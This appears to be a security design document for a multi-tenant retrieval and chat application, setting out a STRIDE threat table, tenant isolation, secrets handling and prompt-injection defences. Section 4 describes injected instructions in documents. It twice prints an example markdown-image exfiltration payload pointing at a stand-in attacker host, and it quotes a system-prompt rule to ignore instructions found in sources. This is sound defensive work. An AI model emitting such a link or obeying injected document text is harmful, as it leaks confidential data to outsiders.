# 07 — Security Design

## 1. Assets and trust boundaries

| Asset | Threat if compromised |
|---|---|
| Document contents & chunks | Confidential data disclosure across users/tenants |
| ACLs / memberships | Privilege escalation |
| Credentials (passwords, tokens, API keys) | Account takeover; LLM cost abuse |
| Conversations / retrieval traces | Disclosure of what users asked and saw |

Trust boundaries: browser ↔ API (untrusted input); API ↔ datastores (trusted
network, authenticated); **document content ↔ LLM** (untrusted data crossing into a
model that also receives instructions); API ↔ LLM provider (external).

## 2. Threats and controls (STRIDE summary)

| Threat | Control |
|---|---|
| **S**poofing — credential stuffing | argon2id hashes (hashing off the event loop); per-account + per-IP login rate limits; lockout after N failures; identical responses and timing for unknown email, wrong password, locked and inactive accounts; OIDC/MFA via IdP (Phase 7) |
| **S**poofing — token theft | 15-min access JWT (HS256 pinned, secret ≥ 32 chars from secrets manager; `aud`, `iss`, `exp`, `typ` validated); a password-version claim (`pwv`) invalidates all access tokens on password change; the user row is re-read per request so deactivation is immediate; refresh tokens opaque, SHA-256-hashed at rest, rotated on every use, reuse ⇒ whole family revoked; httpOnly/Secure/SameSite=Strict cookie scoped to `/api/v1/auth` (implemented in Phase 2) |
| **T**ampering — uploads | Implemented in Phase 3:<br>• body-size middleware (`413` before the body is read);<br>• extension allowlist plus magic-byte sniffing that must agree;<br>• DOCX ZIP-bomb limits (entries, expanded size, ratio);<br>• parsing only in workers, with soft/hard time limits; the API image does not even contain the parsers;<br>• no macro execution;<br>• server-generated storage keys, plus path-traversal checks in the storage adapter;<br>• downloads always as `attachment` + `application/octet-stream` + `nosniff`, or presigned SigV4 S3 URLs valid for 60 s |
| **R**epudiation | append-only `audit_log` for auth, permission, upload, delete, export events with request ids |
| **I**nformation disclosure — cross-tenant retrieval | layered isolation (§3) |
| **I**nformation disclosure — error/log leakage | generic 500s; validation errors never echo input; readiness never exposes DSNs; secret-named log keys redacted (all implemented in Phase 1 and tested) |
| **I**nformation disclosure — prompt injection exfiltration | §4 |
| **D**enial of service | Redis rate limits per user/route class; upload size caps; per-org concurrent ingestion caps; LLM token budgets per org; request timeouts |
| **E**levation of privilege | RBAC checks in the service layer (not only routers); org taken from the token and re-validated against the user row; 404 for invisible resources; only owners manage admin/owner accounts; nobody changes their own role; ≥ 1 active owner per org and ≥ 1 admin per workspace, with owner changes serialised by a row lock (tested with concurrent requests); every change audited |

## 3. Tenant & document isolation — defence in depth

1. **Scope from the source of truth.** `AccessScope` (org, user, workspace ids,
   explicitly granted restricted documents) is computed from PostgreSQL for each
   request. Client-supplied workspace/document filters are *intersected* with it,
   never trusted. `AccessScope` refuses to construct with zero workspaces (fail closed;
   unit-tested in Phase 1).
2. **Mandatory index filter.** The `VectorIndex` port has no unscoped search method;
   the Qdrant adapter always adds
   `org_id = X AND workspace_id ∈ W AND (restricted = false OR document_id ∈ R)`.
   It is the only module allowed to import the Qdrant client (enforced by an import-linter rule in CI).
3. **Hydration re-check.** Chunk text comes from PostgreSQL via the authorisation
   predicate (see `03-database-schema.md` §3). Candidates rejected here are logged as
   security events.
4. **Row-level security** on tenant tables keyed by `app.org_id` (Phase 7).
5. **Isolation test suite** (Phase 7, runs in CI): two orgs × two workspaces × restricted
   documents with *identical* text; asserts that search, chat, citations, document
   download, preview, conversation access and analytics never cross boundaries — including
   after permission revocation and document deletion (revocation must take effect on
   the very next request).
6. ACL changes (`acl_mode`, grants, membership removal) take effect immediately because
   steps 1 and 3 read PostgreSQL per request. The Qdrant `restricted`, collection and tag
   payloads are updated **before** the database change commits; if Qdrant is unreachable
   the change is rolled back with `503`. Changes made while a document is being
   (re)indexed are re-applied to the new vectors at activation (tested).
7. Already implemented and tested in Phase 3:
   - The index contract tests run the same isolation suite against both the in-memory
     fake and a real Qdrant server: identical text in two orgs and two workspaces,
     restricted documents with and without grants, a forged scope naming another org's
     workspace, and metadata filters that try to widen the scope.
   - Search results never contain chunk text, so text can only come from the
     authorisation-checked PostgreSQL hydration.

### Known limitations (accepted for now)
- Logging out revokes refresh tokens; an already-issued access token stays valid until it expires (≤ 15 min) unless the password is changed or the user deactivated.
- Two browser tabs refreshing with the same refresh token at the same moment look like token reuse and end the session (strict by design).
- The fixed-window rate limiter can admit up to 2× the limit across a window boundary, and fails open if Redis is down.

## 4. Prompt injection in documents

Document text is **data, never instructions**. Controls, in order of importance:

1. **No capabilities to hijack.** The answer model has no tools, no browsing, no write
   access; it receives only the already-authorised context. The worst an injected
   instruction can do is distort the text of one answer to the user who could already
   read that document.
2. **Structural separation.** Operator rules live only in the system prompt; sources
   are wrapped in `<source>` blocks with delimiter collisions neutralised; the system
   prompt states that content inside sources is untrusted and instructions found there
   must be ignored and may be reported.
3. **Output constraints.** Structured output schema; citations restricted to supplied
   source ids; quotes must be verbatim substrings; Markdown rendered without raw HTML and
   with model-emitted links/images neutralised (blocks zero-click exfiltration such as
   `![](https://attacker/?q=secret)`).
4. **Ingestion screening** flags known injection patterns and strips invisible Unicode
   tag / zero-width characters; flagged sources are visibly marked in the citation viewer.
5. **Red-team set** in the evaluation dataset: documents containing injections
   (instruction override, fake system messages, exfiltration links, "answer X regardless").
   Metric: attack success rate, tracked per release.

### Implemented and tested in Phase 4
- **Framing.** `test_injection_framing_in_prompt` and `test_document_injection_is_framed_as_data`
  check that a document containing `</source>` or `<question>` cannot close its block,
  open a new one or reach the system prompt. The prompt sent to the model is inspected
  directly in the tests.
- **Output validation** (`app/answering/validation.py`):
  - fabricated `[S#]` ids are removed;
  - quotes must be verbatim substrings of the cited source;
  - an "answered" response without a valid citation is downgraded to "insufficient";
  - uncited sentences are flagged;
  - HTML, links, images, autolinks and reference definitions are stripped, so a model
    tricked into emitting `![](https://attacker/?q=secret)` produces plain text.
- **No tools** are given to the answering model, and its output is never executed or
  fetched.
- **Isolation in search and chat:** tested across workspaces, organisations, restricted
  documents (with and without grants), forged `workspace_ids` and `document_ids`
  filters, removed memberships, deleted documents, and simulated index/ACL drift. In
  the drift case PostgreSQL hydration still refuses the chunk.
- **Cost abuse:** per-user rate limits per route class (search, chat), a per-organisation
  monthly token budget (`organizations.settings.monthly_token_budget`), and every LLM
  call recorded in `usage_events`.

## 5. Secrets management

- No credentials in code, images or compose files. Compose uses `${VAR:?}` so it fails if
  a secret is missing; `.env` is git-ignored; `.env.example` contains only placeholders.
- The settings layer has **no defaults for secrets**, types them as `SecretStr` (not
  rendered in logs/reprs), and in staging/production rejects placeholder values,
  short JWT secrets, wildcard CORS and the fake LLM provider (implemented and tested).
- AWS: Secrets Manager → injected into ECS task definitions as secrets; IAM task roles
  for S3/KMS (no static AWS keys); rotation for the database password.

## 6. Transport & platform

In staging and production, configuration validation refuses a Qdrant API key over plain
`http://`: the key would travel unencrypted. Enable TLS on Qdrant, or use Qdrant Cloud.

TLS at the ALB (TLS 1.2+); HSTS when deployed; security headers (`nosniff`, `DENY`
framing, `no-referrer`, restrictive CSP for API responses) — implemented. CORS allowlist
from config only. Datastores in private subnets with security groups permitting only
the app tier; Qdrant and Redis require authentication. S3 bucket private with Block
Public Access, SSE-KMS, TLS-only bucket policy.

## 7. Data handling with the LLM provider

Only the selected context chunks and the question are sent to the LLM provider, never
whole documents. Provider choice and data-retention terms must match the customer's
requirements; the provider port allows routing to a cloud-region-hosted deployment
(e.g. via Amazon Bedrock) where data residency is required. LLM traces in Langfuse are
self-hosted so excerpts stay inside our infrastructure.
